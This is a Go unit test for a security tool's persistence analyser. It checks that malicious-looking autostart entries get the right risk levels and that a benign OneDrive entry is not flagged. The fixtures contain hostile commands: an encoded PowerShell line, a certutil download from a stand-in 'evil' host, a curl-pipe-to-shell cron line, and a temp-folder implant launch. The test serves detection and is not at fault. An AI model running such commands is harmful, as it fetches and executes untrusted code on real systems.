package persistence

import (
	"testing"

	"github.com/rayk0l/corvus/internal/core"
)

func TestAnalyseEntries(t *testing.T) {
	entries := []rawEntry{
		{"HKCU Run", "Updater", `powershell -enc SGVsbG8=`},                     // HIGH encoded
		{"HKLM Run", "Stager", `certutil -urlcache -f http://evil/x.exe x.exe`}, // HIGH download
		{"/etc/cron.d/backup", "line 1", `curl http://evil.sh | sh`},            // CRITICAL pipe-to-shell
		{"Startup Folder", "run.bat", "start C:\\Temp\\implant.exe"},            // MEDIUM temp
		{"HKCU Run", "OneDrive", `"C:\Users\bob\AppData\Local\Microsoft\OneDrive\OneDrive.exe" /background`},
	}
	got, err := analyseEntries(nil, entries)
	if err != nil {
		t.Fatal(err)
	}

	risks := map[string]core.RiskLevel{}
	for _, f := range got {
		name := f.Details["name"].(string)
		risks[name] = f.Risk
	}

	if risks["Updater"] != core.RiskHigh {
		t.Errorf("encoded cmd: want HIGH")
	}
	if risks["Stager"] != core.RiskHigh {
		t.Errorf("certutil: want HIGH")
	}
	if risks["line 1"] != core.RiskCritical {
		t.Errorf("pipe-to-shell: want CRITICAL")
	}
	if risks["run.bat"] != core.RiskMedium {
		t.Errorf("temp exec: want MEDIUM")
	}
	if _, flagged := risks["OneDrive"]; flagged {
		t.Error("benign OneDrive autostart must not flag")
	}
}
